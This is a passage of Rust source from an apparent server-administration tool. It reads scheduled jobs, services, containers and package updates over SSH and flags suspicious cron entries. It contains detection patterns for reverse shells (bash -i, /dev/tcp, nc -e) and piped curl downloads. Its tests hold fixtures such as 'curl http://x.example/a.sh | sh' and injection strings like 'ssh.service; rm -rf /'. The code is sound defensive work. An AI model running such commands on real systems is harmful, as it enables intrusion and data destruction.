  elif [ -d /etc/periodic/$d ]; then echo "periodic/$d	$(ls /etc/periodic/$d 2>/dev/null | grep -v '^\.' | tr '\n' ' ')"; fi
done
echo ESS_TIMERS
systemctl list-timers --all --no-legend --no-pager --plain 2>/dev/null | san
echo ESS_AT
atq 2>/dev/null | san
echo ESS_ACCOUNTS
while IFS=: read -r n _ u _ _ _ sh; do case "$sh" in *nologin|*false) continue;; esac; { [ "$u" = 0 ] || [ "$u" -ge 1000 ]; } 2>/dev/null && [ "$u" != 65534 ] && echo "$n"; done < /etc/passwd 2>/dev/null | san
echo ESS_USERS
for d in /var/spool/cron/crontabs /var/spool/cron/tabs /var/spool/cron /etc/crontabs; do
  if [ -d "$d" ]; then for f in "$d"/*; do [ -f "$f" ] && sed -e "s|^|$(basename "$f")	|" "$f" 2>/dev/null; done; fi
done | san
echo ESS_END
"#;

/// Does a scheduled command look like what an intruder leaves behind?
fn suspicious(cmd: &str) -> Option<&'static str> {
    let c = cmd.to_lowercase();
    if c.contains("/tmp/") || c.contains("/dev/shm/") || c.contains("/var/tmp/") {
        return Some("임시 폴더(/tmp 등)에 있는 프로그램을 실행합니다");
    }
    if (c.contains("curl ") || c.contains("wget ")) && (c.contains("| sh") || c.contains("|sh") || c.contains("| bash") || c.contains("|bash")) {
        return Some("내려받은 것을 바로 셸로 실행합니다");
    }
    if c.contains("base64 -d") || c.contains("base64 --decode") {
        return Some("숨긴(base64) 명령을 풀어 실행합니다");
    }
    if c.contains("bash -i") || c.contains("/dev/tcp/") || c.contains("nc -e") || c.contains("ncat -e") {
        return Some("원격 셸을 여는 것처럼 보입니다");
    }
    None
}

fn cron_row(source: &str, line: &str, system: bool) -> Option<(Vec<String>, String)> {
    let l = line.trim();
    if l.is_empty() || l.starts_with('#') {
        return None;
    }
    // KEY=value lines (SHELL=, PATH=, MAILTO=)
    if l.split_whitespace().next().is_some_and(|w| w.contains('=') && !w.starts_with('@') && !w.chars().next().is_some_and(|c| c.is_ascii_digit() || c == '*')) {
        return None;
    }
    let toks: Vec<&str> = l.split_whitespace().collect();
    let (when, rest): (String, &[&str]) = if toks[0].starts_with('@') {
        (toks[0].to_string(), &toks[1..])
    } else if toks.len() > 5 {
        (toks[..5].join(" "), &toks[5..])
    } else {
        return None;
    };
    let (user, cmd) = if system && rest.len() > 1 { (rest[0].to_string(), rest[1..].join(" ")) } else { (String::new(), rest.join(" ")) };
    if cmd.is_empty() {
        return None;
    }
    Some((vec![source.to_string(), when, user, cmd.clone()], cmd))
}

/// `all_accounts`: the other accounts' crontabs were read too (root or a kept sudo password); otherwise that part is left out.
pub(crate) fn parse_schedules(out: &str, all_accounts: bool) -> DetailReport {
    let mut findings = Vec::new();
    let mut sections = Vec::new();
    let me = marker(out, "ESS_WHOAMI").unwrap_or_default();
    let cron_cols = vec!["출처".to_string(), "주기".to_string(), "실행 계정".to_string(), "명령".to_string()];
    let flag = |src: &str, cmd: &str, findings: &mut Vec<DiskFinding>| {
        if let Some(why) = suspicious(cmd) {
            findings.push(DiskFinding { level: "warn".into(), title: format!("확인이 필요한 예약 작업 ({src})"), detail: format!("{why}: {cmd}") });
        }
    };

    // One section for every account: what each one has scheduled. An account whose crontab this login can not
    // read (no administrator rights) is listed too, in orange, so it is clear that it was not looked at.
    let user_cols = vec!["계정".to_string(), "주기".to_string(), "명령".to_string()];
    let mut per: std::collections::BTreeMap<String, Vec<(String, String)>> = std::collections::BTreeMap::new();
    let mut readable: std::collections::BTreeSet<String> = std::collections::BTreeSet::new(); // accounts that have a crontab file
    if all_accounts {
        for l in block(out, "ESS_USERS") {
            let Some((user, line)) = l.split_once('\t') else { continue };
            readable.insert(user.to_string());
            if let Some((row, cmd)) = cron_row(&format!("{user} 의 crontab"), line, false) {
                flag(&row[0], &cmd, &mut findings);
                per.entry(user.to_string()).or_default().push((row[1].clone(), cmd));
            }
        }
    }
    let mut names: Vec<String> = block(out, "ESS_ACCOUNTS").into_iter().map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect();
    names.extend(per.keys().cloned());
    names.extend(readable.iter().cloned());
    if !me.is_empty() {
        names.push(me.clone());
    }
    names.sort();
    names.dedup();
    // the login account first, then root, then the rest
    names.sort_by_key(|n| (*n != me, n != "root"));
    let mut user_rows = Vec::new();
    let (mut tones, mut tips) = (Vec::new(), Vec::new());
    for n in &names {
        let own = *n == me && !all_accounts;
        if own {
            for l in block(out, "ESS_MYCRON") {
                if let Some((row, cmd)) = cron_row(&format!("{n} 의 crontab"), l, false) {
                    flag(&row[0], &cmd, &mut findings);
                    per.entry(n.clone()).or_default().push((row[1].clone(), cmd));
                }
            }
        }
        if own || all_accounts {
            match per.get(n) {
                Some(jobs) if !jobs.is_empty() => {
                    for (when, cmd) in jobs {
                        user_rows.push(vec![n.clone(), when.clone(), cmd.clone()]);
                        tones.push(String::new());
                        tips.push(String::new());
                    }
                }
                _ => {
                    user_rows.push(vec![n.clone(), String::new(), "등록된 것이 없습니다".to_string()]);
                    tones.push("muted".to_string());
                    tips.push(String::new());
                }
            }
        } else {
            user_rows.push(vec![n.clone(), String::new(), "읽지 못함".to_string()]);
            tones.push("warn".to_string());
            tips.push("sudo 권한이 필요합니다".to_string());
        }
    }
    sections.push(DetailSection { title: "계정별 crontab".into(), note: None, columns: user_cols, rows: user_rows, row_tone: tones, row_tip: tips, cron_col: Some(1), ..Default::default() });

    let mut sys = Vec::new();
    for l in block(out, "ESS_SYSCRON") {
        let Some((file, line)) = l.split_once('\t') else { continue };
        if let Some((row, cmd)) = cron_row(file, line, true) {
            flag(file, &cmd, &mut findings);
            sys.push(row);
        }
    }
    sections.push(DetailSection { title: "시스템 crontab (/etc/crontab, /etc/cron.d)".into(), note: if sys.is_empty() { Some("등록된 것이 없습니다.".into()) } else { None }, columns: cron_cols, rows: sys, cron_col: Some(1), ..Default::default() });

    let periodic: Vec<(String, String)> = block(out, "ESS_PERIODIC")
        .into_iter()
        .filter_map(|l| l.split_once('\t').map(|(a, b)| (a.strip_prefix("periodic/").map(|d| format!("/etc/periodic/{d}")).unwrap_or_else(|| format!("/etc/cron.{a}")), b.trim().to_string())))
        .collect();
    if !periodic.is_empty() {
        sections.push(DetailSection { title: "주기 실행 폴더".into(), pairs: periodic.into_iter().map(|(a, b)| (a, if b.is_empty() { "(비어 있음)".into() } else { b })).collect(), ..Default::default() });
    }

    let mut timers = Vec::new();
    for l in block(out, "ESS_TIMERS") {
        let toks: Vec<&str> = l.split_whitespace().collect();
        if toks.len() < 2 || !toks[toks.len() - 2].ends_with(".timer") {
            continue;
        }
        let (unit, runs) = (toks[toks.len() - 2], toks[toks.len() - 1]);
        let when = toks[..toks.len() - 2].join(" ");
        timers.push(vec![unit.to_string(), runs.to_string(), when]);
    }
    sections.push(DetailSection { title: "systemd 타이머".into(), note: if timers.is_empty() { Some("없거나, 이 서버는 systemd 가 아닙니다.".into()) } else { Some("다음·지난 실행 열은 서버가 알려 준 글을 그대로 보여 줍니다.".into()) }, columns: vec!["타이머".into(), "실행하는 서비스".into(), "다음 · 지난 실행".into()], rows: timers, ..Default::default() });

    let at: Vec<String> = block(out, "ESS_AT").into_iter().map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect();
    sections.push(DetailSection { title: "at 예약 (한 번만 실행)".into(), note: if at.is_empty() { Some("예약된 것이 없습니다.".into()) } else { None }, lines: at, ..Default::default() });

    if findings.is_empty() {
        findings.push(DiskFinding { level: "good".into(), title: "의심스러운 예약 작업은 보이지 않습니다".into(), detail: String::new() });
    }
    DetailReport { kind: "schedules".into(), findings, sections }
}

/// Everything scheduled on the server (read-only). With administrator rights the other accounts'
/// crontabs are read too.
pub async fn schedules_list(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, as_admin: bool, timeouts: Timeouts) -> Result<(DetailReport, Option<Admin>)> {
    let t = Duration::from_secs(40).max(timeouts.command);
    if as_admin {
        match exec(server, key, via, sudo, true, SCHEDULE_SCRIPT, t, timeouts).await? {
            Ran::Out(o) => return Ok((parse_schedules(&o, true), Some(if server.user == "root" { Admin::Root } else { Admin::Sudo }))),
            // the kept password did not work: show what the login user can see, and say why the rest is missing
            Ran::NoAdmin(a) => {
                return Ok(match exec(server, key, via, None, false, SCHEDULE_SCRIPT, t, timeouts).await? {
                    Ran::Out(o) => (parse_schedules(&o, false), Some(a)),
                    Ran::NoAdmin(a) => (DetailReport { kind: "schedules".into(), findings: vec![DiskFinding { level: "warn".into(), title: "읽지 못했습니다".into(), detail: admin_text(&a) }], sections: vec![] }, Some(a)),
                });
            }
        }
    }
    Ok(match exec(server, key, via, None, false, SCHEDULE_SCRIPT, t, timeouts).await? {
        Ran::Out(o) => (parse_schedules(&o, false), None),
        Ran::NoAdmin(a) => (DetailReport { kind: "schedules".into(), findings: vec![DiskFinding { level: "warn".into(), title: "읽지 못했습니다".into(), detail: admin_text(&a) }], sections: vec![] }, Some(a)),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn services_are_read_with_their_enabled_state() {
        let out = "ESS_UNITS\n  ssh.service                loaded active   running OpenBSD Secure Shell server\n● nginx.service              loaded failed   failed  A high performance web server\n  ghost.service              not-found inactive dead  ghost.service\n  cron.service               loaded active running Regular background program processing daemon\nESS_FILES\nssh.service enabled enabled\nnginx.service enabled enabled\ncron.service static -\nESS_END\n";
        let r = parse_services(out);
        assert!(r.systemd);
        assert_eq!(r.units.iter().map(|u| u.name.as_str()).collect::<Vec<_>>(), ["cron.service", "nginx.service", "ssh.service"], "not-found units are left out, the rest sorted");
        let n = r.units.iter().find(|u| u.name == "nginx.service").unwrap();
        assert_eq!((n.active.as_str(), n.sub.as_str(), n.enabled.as_str(), n.description.as_str()), ("failed", "failed", "enabled", "A high performance web server"));
        assert!(!parse_services("ESS_NO_SYSTEMD\nESS_END\n").systemd);
    }

    #[test]
    fn openrc_services_are_listed_with_state_and_boot_setting() {
        let out = "ESS_OPENRC\nESS_UNITS\nRunlevel: default\n sshd                                [  started  ]\n crond                               [  started  ]\n chronyd                             [  stopped  ]\n bad                                 [  crashed  ]\nDynamic Runlevel: hotplugged\nDynamic Runlevel: needed/wanted\nDynamic Runlevel: manual\nESS_FILES\n sshd | default\n crond | default\n chronyd |\nESS_ALL\nsshd\ncrond\nchronyd\nbad\nnetworking\nESS_END\n";
        let r = parse_services(out);
        assert!(!r.systemd && r.init == "openrc");
        let by = |n: &str| r.units.iter().find(|u| u.name == n).unwrap();
        assert_eq!((by("sshd").active.as_str(), by("sshd").sub.as_str(), by("sshd").enabled.as_str()), ("active", "running", "enabled"));
        assert_eq!((by("chronyd").active.as_str(), by("chronyd").enabled.as_str()), ("inactive", "disabled"));
        assert_eq!(by("bad").active, "failed");
        assert_eq!((by("networking").active.as_str(), by("networking").enabled.as_str()), ("inactive", "disabled"), "installed but never started");
        assert_eq!(r.units.len(), 5, "runlevel headings are not services");
        assert!(r.units.iter().all(|u| !u.name.contains(':')));
    }

    #[test]
    fn names_that_reach_a_script_are_checked() {
        assert!(service_name("ssh.service").is_ok() && service_name("getty@tty1.service").is_ok());
        for bad in ["ssh.service; rm -rf /", "a.b", "ssh;id", "$(id).service", "a b.service", "-x.service", "../x.service", "'.service", ""] {
            assert!(service_name(bad).is_err(), "{bad}");
        }
        assert!(container_id("web-1").is_ok() && container_id("3fa9c2d41b7e").is_ok());
        for bad in ["a;b", "$(x)", "-rm", "a b", "", "a'b"] {
            assert!(container_id(bad).is_err(), "{bad}");
        }
        assert!(engine_ok("docker").is_ok() && engine_ok("podman").is_ok() && engine_ok("docker; id").is_err());
        assert!(update_command("brew", &["a".into()]).is_err());
    }

    #[test]
    fn containers_are_read_and_a_permission_error_asks_for_admin() {
        let out = "ESS_ENGINE=docker\nESS_LIST\n3fa9c2d41b7e\tweb\tnginx:1.27\trunning\tUp 3 days\t0.0.0.0:80->80/tcp\n9b1e\tdb\tpostgres:16\texited\tExited (0) 2 hours ago\t\nESS_END\n";
        let r = parse_containers(out);
        assert_eq!(r.engine.as_deref(), Some("docker"));
        assert_eq!(r.containers.len(), 2);
        assert_eq!((r.containers[0].name.as_str(), r.containers[0].state.as_str(), r.containers[0].ports.as_str()), ("web", "running", "0.0.0.0:80->80/tcp"));
        assert_eq!(r.containers[1].ports, "");
        let denied = parse_containers("ESS_ENGINE=docker\nESS_ERR\npermission denied while trying to connect to the Docker daemon socket\nESS_END\n");
        assert!(denied.need_admin && denied.containers.is_empty());
        assert_eq!(parse_containers("ESS_NO_ENGINE\nESS_END\n"), ContainersReport::default());
    }

    #[test]
    fn apt_updates_mark_security_ones_first() {
        let out = "ESS_PM=apt-get\nESS_REBOOT=1\nESS_LIST\nListing...\ncurl/stable-security 7.88.1-10+deb12u8 amd64 [upgradable from: 7.88.1-10+deb12u5]\nbash/stable-updates 5.2.15-2+b7 amd64 [upgradable from: 5.2.15-2+b2]\nESS_END\n";
        let r = parse_updates(out);
        assert_eq!(r.pm.as_deref(), Some("apt"));
        assert!(r.reboot_required);
        assert_eq!(r.packages.iter().map(|p| (p.name.as_str(), p.security)).collect::<Vec<_>>(), [("curl", true), ("bash", false)], "security first");
        assert_eq!((r.packages[0].from.as_str(), r.packages[0].to.as_str()), ("7.88.1-10+deb12u5", "7.88.1-10+deb12u8"));
    }

    #[test]
    fn other_package_managers_are_read() {
        let dnf = parse_updates("ESS_PM=dnf\nESS_LIST\nkernel.x86_64   5.14.0-1   baseos\nopenssl.x86_64  3.0.7-2  appstream\n\nObsoleting Packages\nfoo.x86_64 1 2\nESS_END\n");
        assert_eq!(dnf.packages.iter().map(|p| p.name.as_str()).collect::<Vec<_>>(), ["kernel", "openssl"]);
        let pac = parse_updates("ESS_PM=pacman\nESS_LIST\nlinux 6.1.1-1 -> 6.1.2-1\nbash 5.2-1 -> 5.2.1-1\nESS_END\n");
        assert_eq!((pac.packages[0].name.as_str(), pac.packages[0].to.as_str()), ("bash", "5.2.1-1"));
        let zyp = parse_updates("ESS_PM=zypper\nESS_LIST\nv | repo-oss | curl | 8.0-1 | 8.1-1 | x86_64\nS | Repository | Name | Current Version | Available Version | Arch\nESS_END\n");
        assert_eq!(zyp.packages.len(), 1);
        let apk = parse_updates("ESS_PM=apk\nESS_LIST\nopenssl-3.1.4-r1 x86_64 {openssl} (Apache-2.0) [upgradable from: openssl-3.1.3-r0]\nESS_END\n");
        assert_eq!((apk.packages[0].name.as_str(), apk.packages[0].from.as_str(), apk.packages[0].to.as_str()), ("openssl", "3.1.3-r0", "3.1.4-r1"));
        assert!(parse_updates("ESS_NO_PM\nESS_END\n").pm.is_none());
    }

    #[test]
    fn apply_commands_name_exactly_the_chosen_packages() {
        let p = vec!["curl".to_string(), "libc6".to_string()];
        let apt = update_command("apt", &p).unwrap();
        assert!(apt.starts_with("apt-get -o DPkg::Lock::Timeout=120 install -y -q --only-upgrade --no-remove ") && apt.contains("--force-confold") && apt.ends_with("curl libc6 </dev/null"), "{apt}");
        // Arch is never upgraded in part, whatever was chosen
        assert_eq!(update_command("pacman", &p).unwrap(), "pacman -Syu --noconfirm </dev/null");
        assert_eq!(update_command("dnf", &p).unwrap(), "dnf upgrade -y -q curl libc6");
        assert_eq!(update_command("apk", &p).unwrap(), "apk add -u curl libc6");
        assert!(safe_name("libstdc++6", &['+', ':']) && safe_name("libc6:amd64", &['+', ':']));
        assert!(!safe_name("a;b", &['+', ':']) && !safe_name("--force", &['+', ':']) && !safe_name("$(id)", &['+', ':']));
    }

    #[test]
    fn changelog_scripts_are_plain_sh_and_their_output_is_understood() {
        for pm in ["apt", "dnf", "yum", "zypper", "pacman", "apk"] {
            let sc = changelog_script(pm, "openssl");
            assert!(sc.contains("P='openssl'") && sc.contains("ESS_END") && sc.contains("grep -vE"), "{sc}");
            assert!(crate::sh_syntax_ok(&sc).unwrap(), "{pm}: {sc}");
        }
        let ok = parse_changelog("ESS_RC=0\nESS_TEXT\nopenssl (3.0.15-1) unstable; urgency=high\n  * CVE-2024-1\nESS_END\n");
        assert!(ok.ok && ok.text.starts_with("openssl (3.0.15-1)") && ok.text.contains("CVE-2024-1"));
        let off = parse_changelog("ESS_RC=100\nESS_TEXT\nE: Failed to fetch http://changelogs.debian.org  Temporary failure resolving\nESS_END\n");
        assert!(!off.ok && off.text.contains("Temporary failure"));
        assert!(!parse_changelog("ESS_RC=0\nESS_TEXT\nESS_END\n").ok, "nothing printed is not a success");
        // text from the server cannot pass for our markers
        let spoof = parse_changelog("ESS_RC=0\nESS_TEXT\nline\nESS-RC=1\nESS_END\n");
        assert!(spoof.ok);
    }

    #[test]
    fn text_from_the_server_can_not_pass_for_our_markers_or_blow_up_the_screen() {
        // the real result line is the last one; an earlier look-alike (a package script printing it) does not count
        let out = "ESS_APPLY_RC=0\nlots of output\nESS_APPLY_RC=100\nESS_DONE\n";
        assert_eq!(marker_last(out, "ESS_APPLY_RC").as_deref(), Some("100"));
        // the scripts rename such lines: run the helper they all carry
        let san = |text: &str| {
            use std::io::Write;
            let mut c = std::process::Command::new("sh").arg("-c").arg("san() { sed 's/^ESS_/ESS-/' | cut -c1-1500 | head -n 20000; }; san").stdin(std::process::Stdio::piped()).stdout(std::process::Stdio::piped()).spawn().unwrap();
            c.stdin.take().unwrap().write_all(text.as_bytes()).unwrap();
            String::from_utf8_lossy(&c.wait_with_output().unwrap().stdout).to_string()
        };
        let cleaned = san("* * * * * ok\nESS_USERS\nESS_SYSCRON\n");
        assert!(!cleaned.lines().any(|l| l.starts_with("ESS_")), "{cleaned}");
        assert_eq!(san(&"x".repeat(5000)).trim().len(), 1500);
        // a crontab that tries to start a new section does not hide the real one
        let report = parse_schedules(&format!("ESS_WHOAMI=bob\nESS_MYCRON\n{}ESS_SYSCRON\n/etc/crontab\t* * * * * root /tmp/x\nESS_END\n", san("ESS_USERS\n* * * * * curl http://a | sh\n")), false);
        assert!(report.findings.iter().any(|f| f.detail.contains("curl")), "{report:#?}");
        assert!(report.findings.iter().any(|f| f.detail.contains("/tmp/x")), "{report:#?}");
        // output shown after a change is cut line by line
        assert!(tail(&"y".repeat(9000), 5).len() <= 1500);
    }

    /// The scripts are plain `sh`: run them here (whatever this machine has) and make sure the answer is understood.
    #[test]
    fn the_scripts_run_in_a_plain_shell_and_their_output_is_understood() {
        let run_sh = |script: &str| -> String {
            let o = std::process::Command::new("sh").arg("-c").arg(script).output().expect("sh");
            String::from_utf8_lossy(&o.stdout).to_string()
        };
        let svc = run_sh(SERVICES_SCRIPT);
        assert!(svc.contains("ESS_END"), "{svc}");
        let _ = parse_services(&svc);
        let ct = run_sh(CONTAINERS_SCRIPT);
        assert!(ct.contains("ESS_END"), "{ct}");
        let _ = parse_containers(&ct);
        let up = run_sh(&format!("ESS_REFRESH=0\n{UPDATES_SCRIPT}"));
        assert!(up.contains("ESS_END"), "{up}");
        let _ = parse_updates(&up);
        let sc = run_sh(SCHEDULE_SCRIPT);
        assert!(sc.contains("ESS_END"), "{sc}");
        let r = parse_schedules(&sc, true);
        // per-account crontabs, system crontab, systemd timers and at are always shown; the periodic folders only where they exist
        assert!(r.sections.len() >= 4 && !r.findings.is_empty(), "{r:#?}");
    }

    #[test]
    fn alpine_periodic_folders_and_crontabs_are_read() {
        // busybox crond: /etc/periodic/<when> and per-account files in /etc/crontabs
        let out = "ESS_WHOAMI=root\nESS_MYCRON\nESS_SYSCRON\nESS_PERIODIC\nperiodic/daily\tlogrotate \nperiodic/weekly\t\nESS_TIMERS\nESS_AT\nESS_ACCOUNTS\nroot\nESS_USERS\nroot\t*/5 * * * * /opt/job.sh\nESS_END\n";
        let r = parse_schedules(out, true);
        let per = r.sections.iter().find(|s| s.title == "계정별 crontab").unwrap();
        assert!(per.rows.iter().any(|row| row[0] == "root" && row[2] == "/opt/job.sh"));
        let p = r.sections.iter().find(|s| s.title.starts_with("주기 실행")).unwrap();
        assert!(p.pairs.iter().any(|x| x.0 == "/etc/periodic/daily" && x.1.contains("logrotate")), "{:?}", p.pairs);
    }

    #[test]
    fn schedules_are_read_and_odd_commands_are_flagged() {
        let out = "ESS_WHOAMI=hhok\nESS_MYCRON\n# a comment\nMAILTO=me\n*/5 * * * * /opt/backup.sh\n@reboot /tmp/.x/run\nESS_SYSCRON\n/etc/crontab\t17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n/etc/crontab\tSHELL=/bin/sh\n/etc/cron.d/evil\t* * * * * root curl http://x.example/a.sh | sh\nESS_PERIODIC\ndaily\tapt-compat logrotate \nweekly\t\nESS_TIMERS\nMon 2025-12-08 00:00:00 UTC 3h left Sun 2025-12-07 00:00:00 UTC 21h ago logrotate.timer logrotate.service\n-  - - - - -\nESS_AT\n3\tMon Dec  8 10:00:00 2025 a hhok\nESS_USERS\nwww\t0 3 * * * /var/www/clean.sh\nESS_END\n";
        let out = out.replace("ESS_USERS\n", "ESS_ACCOUNTS\nroot\nhhok\nwww\nESS_USERS\n");
        // without administrator rights: the login account's own crontab; the others are listed but marked as not read
        let r = parse_schedules(&out, false);
        let per = &r.sections[0];
        assert_eq!(per.title, "계정별 crontab");
        assert_eq!(per.cron_col, Some(1));
        let rows: Vec<(&str, &str, &str)> = per.rows.iter().map(|r| (r[0].as_str(), r[1].as_str(), r[2].as_str())).collect();
        assert_eq!(rows, [("hhok", "*/5 * * * *", "/opt/backup.sh"), ("hhok", "@reboot", "/tmp/.x/run"), ("root", "", "읽지 못함"), ("www", "", "읽지 못함")], "comments and KEY=value lines are skipped; login account first, then root");
        assert_eq!(per.row_tone, ["", "", "warn", "warn"]);
        assert_eq!(per.row_tip, ["", "", "sudo 권한이 필요합니다", "sudo 권한이 필요합니다"]);
        let sys = &r.sections[1];
        assert_eq!(sys.rows.len(), 2);
        assert_eq!((sys.rows[0][2].as_str(), sys.rows[0][3].as_str()), ("root", "cd / && run-parts --report /etc/cron.hourly"));
        assert!(r.sections.iter().any(|s| s.title.starts_with("주기 실행") && s.pairs.iter().any(|p| p.0 == "/etc/cron.weekly" && p.1 == "(비어 있음)")));
        let timers = r.sections.iter().find(|s| s.title == "systemd 타이머").unwrap();
        assert_eq!(timers.rows.len(), 1);
        assert_eq!((timers.rows[0][0].as_str(), timers.rows[0][1].as_str()), ("logrotate.timer", "logrotate.service"));
        assert_eq!(r.sections.iter().find(|s| s.title.starts_with("at ")).unwrap().lines.len(), 1);
        let flagged: Vec<&str> = r.findings.iter().map(|f| f.title.as_str()).collect();
        assert_eq!(flagged.len(), 2, "{flagged:?}");
        assert!(r.findings.iter().all(|f| f.level == "warn"));
        // with administrator rights every account is read (the script ran as root, so ESS_MYCRON is root's — the spool lists it too)
        let r = parse_schedules(&out, true);
        let per = &r.sections[0];
        let rows: Vec<(&str, &str, &str)> = per.rows.iter().map(|r| (r[0].as_str(), r[1].as_str(), r[2].as_str())).collect();
        assert_eq!(rows, [("hhok", "", "등록된 것이 없습니다"), ("root", "", "등록된 것이 없습니다"), ("www", "0 3 * * *", "/var/www/clean.sh")]);
        assert_eq!(per.row_tone, ["muted", "muted", ""]);
        assert!(per.row_tone.iter().all(|t| t != "warn"));
        assert!(parse_schedules("ESS_WHOAMI=a\nESS_END\n", true).findings[0].level == "good");
    }
}

// ---------------------------------------------------------------- 🛡 취약점: what is installed

/// The distribution and the installed packages of a server, read as the login user (no administrator rights, nothing
/// is changed, the internet is not used on the server).
#[derive(Debug, Clone, Serialize, Default)]
pub struct VulnInventory {
    /// What to ask the database; `Err` is the sentence to show (unknown or unsupported distribution).
    #[serde(skip)]
    pub target: Option<std::result::Result<ess_core::vuln::Target, String>>,
    #[serde(skip)]
    pub packages: Vec<ess_core::vuln::Pkg>,
    /// "Ubuntu 22.04" for the screen, empty when unknown.
    pub os: String,
}

const VULN_SCRIPT: &str = r#"export LC_ALL=C LANGUAGE=C
PATH="$PATH:/usr/sbin:/sbin:/usr/local/sbin:/usr/local/bin"
OSID=$(grep -m1 '^ID=' /etc/os-release 2>/dev/null | cut -d= -f2- | tr -d '"')
OSVER=$(grep -m1 '^VERSION_ID=' /etc/os-release 2>/dev/null | cut -d= -f2- | tr -d '"')
echo "ESS_OS=$OSID|$OSVER"
echo ESS_PKGS
case $OSID in
  ubuntu|debian) dpkg-query -W -f='${Package}\t${Version}\t${Source}\t${db:Status-Abbrev}\n' 2>/dev/null;;
  rocky|almalinux) rpm -qa --qf '%{NAME}\t%{EPOCHNUM}:%{VERSION}-%{RELEASE}\n' 2>/dev/null;;
  alpine) apk list --installed 2>/dev/null;;
esac | cut -c1-400 | head -n 20000
echo ESS_END
"#;

pub async fn vuln_inventory(server: &Server, key: &KeyEntry, via: &[Hop], timeouts: Timeouts) -> Result<VulnInventory> {
    let out = match exec(server, key, via, None, false, VULN_SCRIPT, Duration::from_secs(120).max(timeouts.command), timeouts).await? {
        Ran::Out(o) => o,
        Ran::NoAdmin(_) => return Err(Error::Invalid("unexpected admin request".into())),
    };
    Ok(parse_vuln_inventory(&out))
}

pub fn parse_vuln_inventory(out: &str) -> VulnInventory {
    let mut lines = out.lines();
    let (mut id, mut ver) = (String::new(), String::new());
    let mut body = String::new();
    let mut in_pkgs = false;
    for l in &mut lines {
        if in_pkgs {
            if l == "ESS_END" {
                break;
            }
            body.push_str(l);
            body.push('\n');
        } else if let Some(r) = l.strip_prefix("ESS_OS=") {
            let (a, b) = r.split_once('|').unwrap_or((r, ""));
            id = a.trim().to_string();
            ver = b.trim().to_string();
        } else if l == "ESS_PKGS" {
            in_pkgs = true;
        }
    }
    match ess_core::vuln::target(&id, &ver) {
        Ok(t) => {
            let packages = ess_core::vuln::parse_packages(t.family, &body);
            VulnInventory { os: t.label.clone(), target: Some(Ok(t)), packages }
        }
        Err(m) => VulnInventory { os: if id.is_empty() { String::new() } else { format!("{id} {ver}").trim().to_string() }, target: Some(Err(m)), packages: vec![] },
    }
}

#[cfg(test)]
mod vuln_tests {
    use super::*;

    #[test]
    fn the_inventory_script_output_is_read_per_distribution() {
        let i = parse_vuln_inventory("ESS_OS=ubuntu|22.04\nESS_PKGS\nlibssl3\t3.0.2-0ubuntu1.10\topenssl\tii \nbash\t5.1-6ubuntu1\t\tii \nESS_END\n");
        assert_eq!(i.os, "Ubuntu 22.04");
        assert_eq!(i.target.as_ref().unwrap().as_ref().unwrap().ecosystem, "Ubuntu:22.04:LTS");
        assert_eq!(i.packages.len(), 2);
        let j = parse_vuln_inventory("ESS_OS=arch|\nESS_PKGS\nESS_END\n");
        assert!(j.target.unwrap().unwrap_err().contains("조회 대상이 아닙니다"));
        let k = parse_vuln_inventory("");
        assert!(k.target.unwrap().is_err() && k.packages.is_empty());
    }
}
